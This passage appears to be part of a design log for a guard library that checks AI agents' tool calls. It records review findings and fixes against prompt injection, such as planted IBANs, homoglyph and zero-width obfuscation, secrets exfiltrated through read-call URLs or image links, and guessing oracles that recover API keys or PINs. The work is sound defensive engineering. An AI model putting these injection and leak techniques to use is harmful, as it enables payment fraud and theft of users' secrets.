  So is a prefixed name whose first known verb is a read and that holds no cue (`mailing_list_update`). A read the
  hint agrees with ignores `openWorldHint`, as before (the MCP fixture's `list_issues` stays `read`).
  `tests/unit/test_infer.py::test_read_only_hint_never_lowers_the_name_tier`,
  `tests/property/test_tiers.py::test_read_only_hint_never_lowers_the_name_tier`,
  `tests/property/test_tiers.py::test_read_only_hint_never_lowers_a_verb_behind_a_prefix`,
  `tests/unit/test_infer.py::test_read_only_hint_reads_the_verb_after_a_prefix`.

### Echoed lookup arguments: two values of a record's own, base64, decide

- Record test ("Echoes inside longer arguments", still a gap there): the echoed id beside one stray field that
  reads as data (`{"order_id": X, "region": "EU"}`), and a list of the echo and one other item, confirmed X. A host
  can add one field to anything (a name made from an address, a region). → A record, or a list, confirms an echo
  only beside two distinct values of its own (`context.OWN_VALUES`), each read by the existing `_own_value` rules.
  A real record of an order, a contact or a payment method holds more than one field besides the id, so the tests'
  one-field records were given a second field; the ones kept with one field now assert that nothing is confirmed.
- Encodings ("Echo forms", fourth review): an argument a host base64-decodes before echoing it was not read as its
  decoded value. → `context._decodings` adds the base64 reading (standard or URL-safe, padding optional) of an
  argument of eight characters or more that decodes to printable UTF-8 text holding a letter or digit; an id such
  as `W6390527` decodes to bytes that are no text and is read as itself only. Text over 64 KiB is not read.
- `decide` ("Lookup arguments vouch only through a record", known gap): every leaf of a vouching trusted result was
  `registry` in `extract.base.source_texts`, `kinds.span.field_candidates`, `kinds.listing.object_candidates` and
  the loop's `EntityStore`, so a lookup in the history whose argument came from a drafted or fallback call put the
  value it only repeated on a trusted channel. → `decide` applies `Router.check`'s rule: a leaf under a field that
  repeats the call, or holding a value of the call that the result does not confirm, stays `tool_output`
  (`Observation.only_echoes`); and a mention read in a trusted text that is such a value, or a phrase around one
  (`Observation.names_an_echo`: "We have no record of X."), keeps `tool_output` (`extract.base._unvouched_echoes`),
  where `Router.check` drops the candidate (`router._echoed_by`). What the lookup found beside the echo (a confirmed
  record, `paid with paypal_7644869` in a text naming the order id) stays `registry`. Golden cases have no trusted
  tools, so no byte moves.
- Second review, a regression of the rule above: `names_an_echo` split a mention's text into normalized words, so
  the address `anna.keller@acme.com` a trusted `search_contacts(query="Anna Keller")` found ("Anna Keller
  <anna.keller@acme.com>, Sales") held the run `anna`, a part of the query, and became `tool_output`: the honest
  look-up-then-email flow lost its address in `decide`. → A phrase is read by its whole words, split at white space
  only: an address, an id or a code is one word, read by its own value (`Observation.repeats`, which asks that it be
  a value of the call or a part of one, not that it hold one). "We have no record of eve@evil.example." and "record
  of gift_card" still keep `tool_output`.
- `looks_failed` is still a denylist, and the record test still a heuristic: two stray fields that read as data
  confirm an echo; encodings other than percent, HTML, NFKC, JSON text and base64 are not read.
  `tests/unit/test_guard.py::test_the_echo_beside_one_stray_field_confirms_nothing`,
  `tests/unit/test_guard.py::test_a_base64_argument_echoed_back_decoded_confirms_nothing`,
  `tests/unit/test_value_provenance.py::test_decide_keeps_a_repeated_lookup_argument_off_the_registry_channel`,
  `tests/property/test_check_guard.py::test_decide_never_puts_a_repeated_lookup_argument_on_a_trusted_channel`,
  `tests/unit/test_value_provenance.py::test_an_address_a_name_search_found_vouches_in_decide`,
  `tests/unit/test_value_provenance.py::test_an_address_a_search_only_repeats_stays_untrusted_in_decide`.

### §3.8.5 a value only a tool result showed is held, not the user's

- `Router.check` (and so `Guard`): a value the user typed was the user's even when only an untrusted tool result had
  shown it before ("Relay through tool calls", above: an IBAN an injected email planted, which the user copied into
  "Pay EUR 4812.50 to CH93 …"), so the write ran grounded (`C2.check.grounded`). Refusing it would refuse the user's
  own instruction, which is how people pay invoices. → It is held the way `C3.check.unstated` holds a number only
  the proposer states: in a write, external or critical call, a user-channel value of an identity or amount slot
  that some tool result showed before any user turn did (`router._ToolShown`; a string of four characters or more,
  word-bounded, or a number that is not a whole number below 1000) and that no trusted lookup vouches for is traced
  to that result (`tool_output`, provenance `relayed`) and the call is confirmed under the new rule
  `C6.check.relayed`, bottleneck the first such slot, with the card showing the value. The user's `ok` binds it as
  the user's (as for `C3`). A call that holds both an unstated number and a relayed value is `C3`. With
  `confirm="hold"`, `Guard` puts it in `held` (`Verdict.needs_confirmation`); `confirm="allow"` runs it, as it runs
  every held call. Reads are never held. A value the user said before the tool showed it, or a different value, is
  the user's as before.
- The trace's outcome gains `relayed` (the held slots, beside `unstated`), and `jt.verify` replays a `C6` hold as it
  does a `C3` one: each held slot's channel (`tool_output` for relayed, `generated` for unstated), the reason and the
  caps, so a trace that relabels a held slot does not verify.
- Second review: `_ToolShown` matched a string only as a verbatim, word-bounded copy of `role: tool` text and a
  number only as `_DIGITS` reads it, so the planted IBAN written with other spacing, zero-width characters, HTML
  entities or fullwidth digits, an amount written `4.812,50`, `4 812.50` or `1'250'000`, and the same email passed as
  a declared `Context.observations` entry (as the τ² guard agent passes every result) all ran as `C2`. →
  - Text is compared as a reader sees it (`router._unmasked`: HTML entities unescaped, NFKC, format characters such
    as zero-width spaces dropped), in two forms (`router._shown_forms`): the normalized words, and, for a value
    holding a digit and six letters or digits, the letters and digits alone (`CH9300762011623852957` against `CH93
    0076 2011 6238 5295 7`). A JSON result is also read as its keys and scalars (`router._shown_text`).
  - A tool result's numbers are read in every grouping and with either decimal mark (`router._number_readings`):
    a last `.` or `,` is also read as the decimal mark unless the same mark groups digits before it, and every
    separator dropped is read too. More readings only hold more values.
  - A declared observation has no place among the turns, so it counts as shown before all of them (fail closed).
  - A result that repeats a value of the call it answers (`Observation.called_with`: one of the call's values or a
    word-bounded part of one, confirmed or not, also compared without spaces) did not show it first: the call held
    it. Without this, a user id the customer gave and a lookup echoed in its record would be held on every τ²
    write, since τ² passes results as declared observations.
  - The τ² guard agent's held filter (`--guard-verify off`: the card's call runs as shown on the customer's yes)
    takes `C6` beside `C2`/`C3`.
- Remaining: whole numbers below 1000 are not traced (counts and small sums stand in nearly every result); a value
  the assistant relayed from a tool result is blocked by `router._echoed` (`C1`), not held. A value the result spells
  out another way (`zero zero seven six`, a transliteration, split across fields) is not traced. Because a declared
  observation counts as shown before every turn, a value the user said before such a result showed it is held too,
  unless the result only repeats its own call or a trusted lookup vouches for it: τ² with `--trust none` holds more
  (not measured; no network).
  `tests/unit/test_value_provenance.py::test_a_value_only_a_tool_result_showed_is_held_with_a_card`,
  `tests/unit/test_value_provenance.py::test_the_held_card_runs_once_the_user_confirms_it`,
  `tests/property/test_check_guard.py::test_a_value_only_a_tool_result_showed_is_held_not_the_users`,
  `tests/unit/test_value_provenance.py::test_a_relayed_identity_in_another_form_is_still_held`,
  `tests/unit/test_value_provenance.py::test_a_relayed_amount_in_another_number_format_is_still_held`,
  `tests/unit/test_value_provenance.py::test_a_declared_observation_counts_as_shown_before_every_turn`,
  `tests/unit/test_value_provenance.py::test_a_result_that_repeats_its_own_call_did_not_show_the_value_first`,
  `tests/bench/test_tau2_agent.py::test_a_relayed_hold_runs_when_the_customer_approves_the_card`.

## Merge of the 0.4 fixes (2026-12-07)

`integrate/0.4` merges `fix/fail-closed-edges`, `fix/inference-provenance`, `fix/multiprocess-cards` and
`fix/secrets-everywhere`. Where two of them meet, the merge settles:

- §3.5.1 / §14 `Router.check` without `verify`, a secret beyond guessing: `verify=True` capped a write-side call
  that carries a profile secret beyond guessing outside its secret paths (one the user typed: `C5.check.secret`
  refuses any other) at a card (`secret_value`), but `verify=False`, the `Guard` default, executed it as
  `C2.check.grounded`; and the honest trace of every `verify=False` call holding a hidden value outside a secret
  path, a `C6.check.relayed` hold included, failed `jt.verify` (`secrets`: the marker without the `hidden_value`
  flag, which only a policy input carried) → the cap applies verified or not: an unverified grounded call becomes a
  `C2.check.grounded` confirm card with the cap and its note, and a `C3`/`C6` hold keeps its rule and gains the cap.
  A trace without a policy input records the secret flags (`hidden_value`, `secret_value`) in its own `flags`, and
  verify's `secrets` check reads them there when there is no policy input. With the context, a clear copy fails as
  before; the flag only excuses a marker. Like any `verify=False` card, a resume of it asks no `authorized` answer
  and so abstains (`P4`): the host confirms an unverified card itself (`Guard`), or checks with verification.
- §7.2.4 `tools = "all"` and the outward view: the fallback LLM reads every profile secret as the marker, and a
  marker it copies into its answer is restored (`serve.app._restored_answer`); `Router.check` judges the non-read
  calls → the answer is restored first and the restored call, the one the requester would run, is checked, so a
  restored value the user typed is grounded like the user's own, and a restored secret beyond guessing the user never
  typed is refused (`C5.check.secret`) and dropped. A call's arguments are restored as the JSON they encode: a marker
  the model's JSON escaped (`‹secret›`, Python's `json.dumps` default) was not found, so the call kept the
  literal marker (dropped under `"all"`, relayed with the marker under `"read"`, which told the requester which value
  is the secret), and a secret holding a quote or a backslash broke the JSON. The arguments are re-encoded only when
  a marker was restored.
- §7.2.4 derived routers: `derive_router` keeps `trace_key` and `feedback` (fail-closed-edges) and `pending_store`
  (multiprocess-cards) beside `id_key`, so a request's derived router signs its traces, logs its cards and shares
  the store's spent ids, claims and call links under the same key.
- §3.3.2 `admin` arguments: the inference branch's notes said `SENSITIVE_ARGUMENTS` still held `admin` while this
  file and THREAT_MODEL A4 say no `role` or `admin` argument counts. The code at the branch's last commit already
  agrees with the docs (`role`, `admin`, `collaborator` are `SENSITIVE_HEADS["access"]` words, read as the head of
  the verb's object only; `SENSITIVE_ARGUMENTS` takes `SENSITIVE_OBJECTS["access"]`: `permission`, `privilege`,
  `acl`), and so do the unit tests (`create_ticket(admin)` is `write`). The design the branch intended is the docs'
  (second review: plain writes name an attendee's role or a ticket's admin); the one stale text, the property
  docstring's `add_member(role)` example, now reads `add_member(permissions)`, and a unit test pins that no access
  head word counts as an argument.
- Checked and unchanged: a signed trace is signed over the outward view (`build_trace` scrubs before `sign_trace`),
  so verify with the key and the context passes and a secret written back fails both checks; the cards of one
  secret-bearing call are linked across workers that share a store and an `id_key` (the call mark is an HMAC over
  the real arguments, the kept handle holds them), and no store key or mark holds the secret; a backend that raises
  in a reply turn fails the round closed and an exception that still propagates leaves the router too, and either
  way the resume claim is released (`Router._claimed` releases in `finally`, in memory and in the store); an inferred
  critical tool needs a click on its card like a declared one, and `tiers.critical.reply_confirms` opts it back in.
- Not settled here (pre-existing, found while testing the merge; settled in "Review of the 0.4 integration" below): when a `C3`/`C6` hold's policy re-evaluation is
  neither execute nor confirm (an `authorized` answer missing, so `P4`), the trace records no hold and `jt.verify`
  replays the raw input to `P3.safety.refuse`, failing an honest fail-closed trace (`Pay 4812.50 to <IBAN>, note …`
  after a relayed email, without a currency in the user's turn: the plan asks no `authorized` question).
  Tests: `tests/unit/test_branch_interactions.py`, `tests/serve/test_fallback_outward.py`,
  `tests/unit/test_infer.py::test_an_access_head_word_as_an_argument_keeps_a_write_a_write`.

## Review of the 0.4 integration (2026-12-07)

An adversarial review of `integrate/0.4` raised sixteen findings. Each fix below fails closed; each is pinned by
`tests/unit/test_integration_review.py`. Each fix's test fails on the merge commit (bf440fb); the file's other tests
(the keep-tier and keep-record guards) pass there too. Scripted answers only [I].

- §3.5.1 / §14 the outward view of a loop's observations: `Redactor.outward` rebuilt every observation it changed
  as a plain `Observation`, which forbids a `LoopObservation`'s `items`, `handle` and `error`. So `Agent.run` raised a
  `ValidationError` as soon as a tool result held a profile secret (only then) → an observation is rebuilt as its own
  type and keeps its private state (which call it answers, whether it is linked).
- §3.5.1 / §14 formatted and cut copies of a secret: a number slot labels `737` as `737.00`, and labels, option texts
  and previews are cut to their length before the scrub. Neither copy is a whole token of the secret, so the clear
  label stood beside the marker in Jev's request and the trace (an equality oracle), and the first 15 of an API key's
  20 characters reached Jev → a digit secret also matches with a `.0…` suffix, and every prefix of a secret of three
  characters or more, shorter than the secret and starting a token, is hidden when the cut mark `…` follows it
  (`jevtools.redact.cut_pattern`, `secret_patterns`; the scrub, the `Redactor` and verify's scan read the same
  patterns). On `jt.verify` replay, a value whose decode holds the marker skips the slot's schema check
  (`ResolveContext.replay`): the marker is the hidden value, which the router checked when it bound it. Before that,
  the honest trace of a hidden number binding failed `redecode`.
- §7.2.4 `fallback_llm` and the outward view: (1) only `content` was restored, so the relayed `refusal` kept the
  marker exactly where the requester's guess equalled the PIN → `refusal` is restored like `content`. (2) A read-tier
  call is relayed unjudged, so a secret beyond guessing that only a tool result showed went back into an argument the
  model chose (`get_page(url=…?k=<key>)`) → a relayed read call that carries a secret beyond guessing that the
  user's own turns do not hold, outside the tool's secret paths, is refused (`C5.check.secret`). It is listed in
  `checked_calls` and dropped. A guessable secret is not looked for, since a refusal would name it. (3) Each call was
  checked alone, so the same write twice passed twice, with no idempotency key → `serve.fallback.single_calls`
  drops an exact copy (name and canonical arguments) and, unless the request set `parallel_tool_calls: true`, every
  call to a non-read tool after the first. Each dropped call is listed in `x_jev.dropped_calls`.
- §7.2.4 pending ids and marks per requester: a router's ids are derived from the conversation, so two principals
  with the same conversation and context got one pending id. The router's spent, claim and call marks are keyed by
  that id, so Alice's free-text reply spent Bob's untouched card on every worker sharing the store: Bob's click raised
  `KeyError` (a 500 in serve) → `Router.decide`/`adecide`/`resume`/`aresume` take `scope=` (`decide_turn` passes the
  adapter scope when it names more than the context, e.g. a principal). A session records it, the ids mix it in
  (`secret_tag(id_key, "scope", …)`), the call marks are keyed by it, and a resume under another scope raises
  `PendingScopeError`. Without `scope` the ids are unchanged, so golden fixtures do not move. The 2026-12-03
  entry's per-scope store keys (`pending_key`) stay; the two principals' cards now differ in their ids too.
- §3.3.2 joined verbs: `lookup_and_grant_access` was read from its first verb, so `Guard` passed it unchecked →
  a name whose first verb is a read keeps the fail-safe default (`critical`) when a connector (`and`/`or`/`then`)
  right after that verb leads to a word jevtools does not know as a verb (`get_or_insert_user`), or any connector
  leads to a write word missing from the verb table (`JOINED_WRITES`: replace, reset, grant, lock, …;
  `get_user_and_reset_password`). `list_users_and_groups` stays a read, and so does a name with a cue
  (`read_and_purge_queue` keeps its cue reason).
  `readOnlyHint` still decides such a name.
- §3.3.2 money sent by an external verb: `send_crypto`, `send_tip`, `send_gift_card` and τ²'s `send_certificate`
  were external and executed without a card → an external verb on a money head or object (`EXTERNAL_MONEY_HEADS`:
  the money heads and objects, crypto words, voucher, credit, gift card, certificate) is critical, like a write verb
  on one. `send_balance_reminder` and `update_credit_limit` keep their tier, because the money word is not the head.
- §3.3.2 more permission and credential objects: access heads add `administrator`, `superuser`, `sudoer`,
  `moderator`. `ACCESS_PAIRS` (`access level`, `admin group`) count as objects and as argument names, and `superuser`
  and `sudoer` count as argument names. Credential pairs add `deploy key`, `public key`, `authorized key` (one word
  may stand between: `ssh public key`). `pwd` is a credential word and `code` a head trailer (`pin_code`). The
  2026-12-03 list of acknowledged write-tier names still holds for the words it names (`role`, `admin`, `token`).
- §3.8.5 provenance through confusables and obfuscation: `C6.check.relayed` compared the forms
  `jevtools.router._unmasked` produces, so an IBAN written with Cyrillic С/Н/о, or an address written `eve (at) evil
  (dot) example` / `[at]`, was not seen in the tool result → the shown forms fold Cyrillic, Greek and Armenian
  look-alikes to Latin, fold `o`/`l`/`i` to digits in a compact form that holds a digit or `@`, and undo the common
  `at`/`dot` spellings. A planted value in those forms is held.
- §3.8.5 a trusted tool that answers about its input: `validate_iban(iban)` called with a planted IBAN returns it,
  and a trusted tool's fields vouch → an observation's `confirmed` and `repeats` leave out a value of the call that
  an untrusted result showed earlier (`Context.all_observations` marks them, `_RELAYED_MIN` = 4 characters). The
  tool's own fields (`bank_name`) still vouch.
- §3.8.5 a lookup that found nothing: `status: not_found`, `result: "no match"` or `matched: false` beside two
  stray fields read as a record → a nothing-status (`not_found`, `no match`, `none`, …) under a status-like key, and
  a false `matched`/`ismatch`/`hasmatch`, make `looks_failed` true. `status: failed` on a found record stays a
  record.
- §3.9 verify and the `secret_value` cap: an unsigned `Router.check(verify=False)` trace of a capped write, edited to
  an execute with the flag dropped, passed even with the context → with the context, verify's `secrets` check fails
  an execute of a write-side call whose marker restores to a secret beyond guessing, outside the tool's secret paths,
  without the `secret_value` flag. `policy` fails a `C2.check.grounded` execute of a write-side call that keeps the
  flag. A marker that may stand for two or more secrets is not restored (see THREAT_MODEL §6).
- §3.9 verify and a hold the policy overrode: settles the "Not settled here" item of the merge entry above. When a
  `C3`/`C6` hold's re-evaluation is neither execute nor confirm (`P4`), the router now records the computed hold
  (`unstated`/`relayed`) on the trace (`router._recorded_hold`). verify reads those slots as held channels and
  replays the policy without their channel violation, requiring that every violation is a held slot and that the
  replay gives the recorded rule, which is neither execute nor confirm (`trace._check_overridden_hold`).
- §3.3.2 head-word trailers (friction, kept): `update_push_token`, `set_device_token` and `update_stock_amount`
  stay critical. The rule that reads `token`/`amount` as the head of `update_refresh_token` and
  `update_order_amount` cannot tell them apart from the name alone, and `createInvoiceAmount` must stay critical
  (`tests/property/test_tiers.py`). Declare `x-jev.risk` for these. Recorded in THREAT_MODEL §6.

### Second review (of 22f051a, the fixes above)

Four adversarial reviewers read 22f051a, which had not been reviewed, and raised 26 findings. Each finding the code
had wrong fails closed now and is pinned by `tests/unit/test_integration_review_2.py` (its regression tests fail on
22f051a; its guards, such as the honest traces that must still verify, pass on both). Scripted answers only [I].

- §7.2.4 a card's scope travels with its handle: only the router holding the card live compared scopes, so a worker
  sharing `pending_store` (or the raising router after a restart or an eviction) resumed Alice's kept handle under
  Bob's scope or none, raised a card of her call for Bob, and Bob's click executed her transfer → a card raised under
  a scope records `secret_tag(id_key, "scope", scope)` in `Pending.state["scope"]` (no tag without a scope, so
  unscoped handles and the golden fixtures do not move), and `Router._refuse_scope` refuses a resume whose scope
  tag differs, live or not, in every router sharing the `id_key`. It runs before `_claimed`, with the requester
  context check, so a refused resume claims nothing and spends no other card of the call (before, Bob's refused
  attempt spent Alice's second card). A host that edits a handle's `state` can drop the tag, as it can edit the
  call the handle holds: handles are host data (THREAT_MODEL §6).
- §3.5.1 / §14 copies of a secret only in jevtools' own texts: the cut-prefix and `.00` patterns ran on every scrub,
  the requester's text included. A requester's `735…` went to the fallback model as `‹secret›…`, which no restore
  gave back (one request with all 1000 `NNN…` showed three of four PIN digits, and `sk-live-Q8…` against
  `sk-live-Q9…` extended an API key one character per request); a read call or a `Router.check` write holding the
  right prefix was refused `C5.check.secret`; a requester's `7351.00` came back as `7351` → `secret_pattern` is the
  exact whole token again, and the copies (`formatted_pattern`: a digit secret with a zero fraction; `cut_pattern`:
  a prefix directly before `…`, no whitespace between) are `copy_patterns`, applied by `Redactor.scrub` and
  `scrub_doc` (jevtools' labels, option texts, previews, the Ballot and the records) and never to text someone else
  wrote: `Redactor.outward` hides a message's or a tool result's secrets as whole tokens only
  (`scrub_doc(copies=False)`, `Redactor.outward_text`, also the fallback payload and the LangChain adapter), and
  `requester`, `holds_unguessable` and `restore` read whole tokens only. A cut pattern runs only on a string holding
  `…` and is factored as nested optional groups, so a 100k-character tool result with 20 long secrets costs what the
  whole-token scrub costs. `jt.verify`'s profile scan excuses a copy the conversation itself writes (a requester's
  `7351.00`, which the router now shows Jev as written) and still fails one it does not (a label `7351.00` for a
  typed `7351`).
- §7.2.4 `fallback_llm` and a secret glued to other characters: the restore replaces a marker anywhere, the read-call
  check looked for the key as a whole token, so `k=x‹secret›` was relayed as `k=xsk-live-…` → the check looks for a
  secret beyond guessing the user did not type anywhere in the restored arguments (twelve characters or more, so no
  honest text holds one by chance).
- §7.2.4 `fallback_llm` and relayed text: `content` and `refusal` were restored with such a secret too, so a markdown
  image URL a client fetches carried a key only a tool result had shown → a text the requester reads keeps the
  marker of a secret beyond guessing the user did not type (no oracle: the requester cannot guess it); one the user
  typed is restored as before.
- §7.2.4 duplicate and parallel fallback calls: `canonical_str` keeps key order, so `notify({to, ref})` and
  `notify({ref, to})` were two calls → the dedup key sorts keys at every depth. With `parallel_tool_calls` unset
  (OpenAI's default is true) the upstream could make several write calls, of which jevtools relayed the first and
  dropped the rest silently → with tools, the payload carries `parallel_tool_calls: false` unless the client set it
  `true`; `single_calls` stays the backstop.
- §3.3.2 joined verbs, both directions: the fail-safe rule for a read verb joined to an unknown word made honest
  compound reads critical (`search_and_filter_products`, `fetch_and_summarize_page`; the fallback stopped forwarding
  them) → a word right after the read verb's connector that only reads or reshapes (`JOINED_READS`: filter, rank,
  sort, summarize, parse, count, extract, render, compare, aggregate, validate, translate, highlight, analyze) keeps
  the read; `format` is not one (`get_and_format_disk`). And ordinary verbs after an object stayed reads
  (`get_user_and_close_account`, `…_freeze_…`, `…_settle_…`) → `JOINED_WRITES` adds close, freeze, unfreeze, block,
  void, disburse, remit, settle, release, revert, rollback, push, authorize, impersonate, elevate, escalate,
  invalidate, expire, kick, mute, nuke, mint, burn, redeem, endorse, award, sign, provision, allocate, shutdown,
  reboot, sudo, chmod, chown. Words that are nouns as often as verbs (tag, label, issue, claim, commit, flag, mark,
  verify) stay out: `list_repos_and_tags` is a read, and so is `get_user_and_tag_account` (THREAT_MODEL §6).
- §3.3.2 tier friction (kept): the money head `credit` makes `set_movie_credits` and `update_photo_credit` critical,
  `certificate` among the external money heads makes `send_ssl_certificate` critical, and `get_and_format_report`
  keeps the fail-safe default. Each fails closed (a card), the name alone cannot tell them from `add_credit` or τ²'s
  `send_certificate`, and `x-jev.risk` settles them. `send_eth_transaction(to, value)` stays external (`eth` is not
  the head). Recorded in THREAT_MODEL §6.
- §3.8.5 one reading of what a result showed: `_mark_relayed` normalized the untrusted result with `_echo_norm`
  only, so a trusted validator still vouched for a planted IBAN written with Cyrillic letters, an HTML entity, letter
  O or fullwidth digits, which `C6` holds without the validator → it reads the result with
  `router._shown_forms(_shown_text(...))`, the forms `_ToolShown` reads, and folds look-alike digits in the echo.
- §3.8.5 honest values held as relayed: packing addresses made `ann@acme.com` a part of `joann@acme.com` (and
  `li@corp.com` of `bill@corp.com` once `l`/`i` fold to digits), and folding every Cyrillic letter with a Latin twin
  reduced `Ростов` and `Росток` to the same Latin fragments → an address is matched word-bounded only (a value with
  `@` is never packed; `eve @ evil.example` is undone with the other address spellings), and a word's look-alike
  letters are folded only when that leaves the word all Latin (`СН93`, `mallоry`), so a word of another script that
  keeps letters of its own stays as it is.
- §3.8.5 a lookup that matched nothing, narrowed: `matched: false` and a `no match` status failed any record, and a
  false `matched` failed a whole list beside one such item (an unreconciled invoice, a clear sanctions screening:
  honest writes were `C1.check.ungrounded`) → `matched`/`ismatch`/`hasmatch` left `_OK_FLAGS` (so no list's
  any-item rule reads them), and they and the no-match words (`_NO_MATCH_STATUS`) fail a result only beside fewer
  than three filled fields of its own (`_RECORD_FIELDS`: not echoed, not a status, a message or an envelope). The
  not-found words (`not_found`, `nonexistent`, `no_results`, …) still fail whatever stands beside them: no record
  has them as its own state, and a full record that says so is contradictory, so it vouches for nothing.
- §3.9 verify and a recorded hold: `_check_overridden_hold` checked only each listed slot's channel, so a hold
  naming a slot the router never held verified clean → the recorded hold must be the slots `Router.check`'s notes
  name (`check: numbers neither…`, `check: values only a tool result showed…`), of a write-side tool, bound from
  proposed values. Without a signature this is consistency, not authenticity (A9). The regression test of the first
  review now relabels the honest hold to an execute and asserts that `channels` and `policy` fail.
- §3.9 verify and a progress line: the router keeps an observation's step (structure), and verify's profile scan read
  `Step 737:` of the state's progress line as a copy of a CVV `737` → the scan skips a progress line's step prefix.
- §3.9 verify residuals (pre-existing, recorded, not changed): an honest click on an offered value of a slot whose
  allow-list lacks `user` fails `channels` (the trace's binding records `user`, not the offered candidate's channel
  that `decode.value_origin` reads), and without the context some honest traces fail (`kinds/listing.py` indexes an
  item pool that is not rebuilt: `shape`; a late-bound path re-decoded to another value: `redecode`). Both fail
  closed (verify reports a failure, never a pass). THREAT_MODEL §6.
- Docs: `Router.decide`'s and DECISIONS' "a resume under another scope raises `PendingScopeError`" now holds in any
  router; the `_Session.scope` docstring and the frontdoor test cite "§7.2.4 pending ids and marks per requester";
  the frontdoor test's cross-echo assertion runs while Alice's card is open and is followed by her click without a
  Jev call; a store-level test pins one `pending_id` under two scopes as two entries; README and SECURITY.md
  describe the fallback's refusals, dropped calls and `parallel_tool_calls`; ARCHITECTURE names `scope`. The
  vocabulary `tests/property/test_tiers.py` copies lists the irregular cue `monies`: without it the filler drew
  `monies` as a plain word once the new string constants changed Hypothesis's draws (a test gap, not a tier change).

### Third review (of a40a46c, the second round of fixes)

Three adversarial reviewers read a40a46c and raised 18 findings. Each finding the code had wrong fails closed now and
is pinned by `tests/unit/test_integration_review_3.py`, whose 34 tests all fail on a40a46c. Every fix narrows an
existing rule; none adds a mechanism. Scripted answers only [I].

- §7.2.4 a scope tag under another `id_key`: the tag is keyed, and `jevtools serve` without `id_key_env` gives each
  process its own random key, so a card replied to after a restart or on another worker was refused
  (`PendingScopeError`) after `decide_turn` had consumed it: a 500, then a lost card. The store had found the card
  under this requester's scope, so → `decide_turn`/`adecide_turn` read that refusal as the documented miss and
  compile a fresh turn; a direct `Router.resume` still raises. The tag stays keyed (an unkeyed digest of a principal
  would name it in the handle).
- §7.2.4 the scope checked on the handle resumed: `_refuse_scope` returned when a str id was unknown, and
  `_resume_flow` read the id again, so a card registered between the two (another thread's decide) was resumed under
  any scope → `_resume_flow` runs `_refuse_scope` again on the handle it resumes. The first check stays, so a
  refused resume still claims nothing.
- §3.5.1 / §14 a history call's arguments are someone else's text: `Redactor.arguments` scrubbed them with the copy
  patterns, so a requester's `sk-live-Q8…` in a call it sent reached the model as `‹secret›…`, which no restore gave
  back (64 guesses per request recovered an API key in 16 requests), and `7351.00` kept the marker → `Redactor.outward`,
  the fallback payload and the LangChain adapter redact a history call with `Redactor.outward_arguments` (secret
  paths, foreign secret names, profile secrets as whole tokens only); `Redactor.arguments` keeps the copies for
  records.
- §3.5.1 / §14 the form of a history call: a call was re-encoded as canonical JSON only when the redaction changed it,
  so a right PIN guess came back compact and a wrong one as written → every JSON-text call of the outward view is
  canonical JSON, changed or not. No golden fixture moves.
- §7.2.4 `fallback_llm`'s "marked": serve read the marker shown for another reason than a profile secret through the
  profile-scrubbing redaction, so a PIN in any history call left the marker in the relay → it reads the payload
  redacted with the secret paths only, as `Redactor.restore_in` does.
- §7.2.4 `parallel_tool_calls`, undone: a40a46c sent `false` with every tool-bearing request, so an upstream that
  rejects the key answered every one 502, and no option could remove it → forwarded only as the client set it, as
  before. `single_calls` keeps one non-read call of an answer; under `tools = "read"` nothing else is relayed.
- §3.3.2 joined reads: a `JOINED_READS` word right after the read verb skipped the fail-safe rule, which looks only
  there, so `get_and_validate_then_capture`, `fetch_and_parse_then_apply` and `fetch_and_render_payment` became
  reads (`Guard` passed an injected capture unchecked) → the exception holds only when every other joined word is a
  known verb or a `JOINED_READS` word and the name has no cue; otherwise the word counts as unknown, as before
  a40a46c. `JOINED_WRITES` keeps its noun-like words (`close`, `release`, `push`, `sign`): the friction they bring
  (`get_orders_and_close_dates`) fails closed and is recorded in THREAT_MODEL §6.
- §3.8.5 blank letters and glued look-alikes: folding look-alikes only in a word they turn all Latin let a Hangul
  filler (`Lo`, drawn blank) or one glued letter keep a spoofed IBAN Cyrillic, and an address split by a filler or
  the braille blank next to `@` was matched by no form → `_unmasked` drops `_BLANKS` (U+115F, U+1160, U+3164,
  U+FFA0, U+2800) as it drops `Cf`, and the packed form folds every look-alike letter whatever the word. The
  word-bounded form keeps the per-word rule, so `Ростов` and `Росток` still differ.
- §3.8.5 a no-match beside stray fields: `matched: false` beside a timestamp, a provider and a region read as a
  record, and its echo of the planted id grounded a refund → a mapping that says it matched nothing
  (`_no_match`: a false `_MATCH_FLAGS` flag or a `_NO_MATCH_STATUS` word) confirms none of its call's values; its
  own fields still count as data, so an unreconciled invoice's IBAN still grounds a payment.
- §3.8.5 `_mark_relayed` and addresses: it still packed an echo with `@`, which `C6` no longer does → it matches
  such an echo word-bounded only, so the two agree.
- §3.9 verify's copy excuse: `copy in text` excused a leaked `7351.00` beside a requester's `17351.00` → a copy is
  excused only when `Redactor.copies_in` finds the same copy in a conversation string.
- Registry number cues: `_number_cue` searched the whole text before each number (quadratic: a 55 KB message took
  minutes of CPU in one request) → it reads the 64 characters before it.
- Recorded, not changed (THREAT_MODEL §6, SECURITY.md): two or more hidden secrets leave the markers where an echo
  copied them, which shows which values the requester wrote are hidden (a fix needs one marker per secret, a change
  of the outward view, and a model asked where the markers are can say so anyway); a secret beyond guessing glued to
  other characters in a tool result reaches `fallback_llm` in clear and a text repeating it is relayed; the
  requester view hides a cut or formatted copy of a secret beyond guessing as written (no card that shows one was
  found); noun-like `JOINED_WRITES` words make some reads critical.
- Tests: the two tests that pinned sending `parallel_tool_calls: false` (`tests/serve/test_fallback.py`,
  `tests/unit/test_integration_review_2.py`) assert again that it is forwarded only as the client set it.

### Fourth review (of 7e84822, the third round of fixes)

A reviewer read 7e84822 and raised 8 findings. Each fails closed now and is pinned by
`tests/unit/test_integration_review_4.py`, whose 45 tests all fail on 7e84822. Every fix narrows an existing rule;
none adds a mechanism. Scripted answers only [I].

- §3.5.1 / §14 ids and the form of a history call: 7e84822 writes every JSON-text history call of the outward view as
  canonical JSON, and `context_digests` compared that with the document as the host sent it, so a call written with
  spaces hid nothing yet made the digests differ, and `Router._ids` mixed in the per-process `id_key`: trace ids,
  pending ids and idempotency keys differed across workers and restarts → the plain document's JSON-text calls are
  canonical too (`canonical_turn`), so only a hidden secret makes the two differ. Arguments with no canonical form
  (NaN) stay as written there. No golden fixture moves.
- §7.2.4 `fallback_llm`'s relayed arguments: a call whose marker was restored was re-encoded with `json.dumps`
  (spaced) and any other passed through as the model wrote it (compact when it copied the outward view), a format
  oracle → arguments that parse are always re-encoded, restored or not; arguments that parse only once a bare marker
  is restored as text are re-encoded too.
- §3.5.1 / §14 a number equal to a secret in a history call: the scrub put a quoted marker in its place, restored as
  a string, while a wrong guess stayed a number (and `7351.0`, which the scrub reads as `7351`, was not restored at
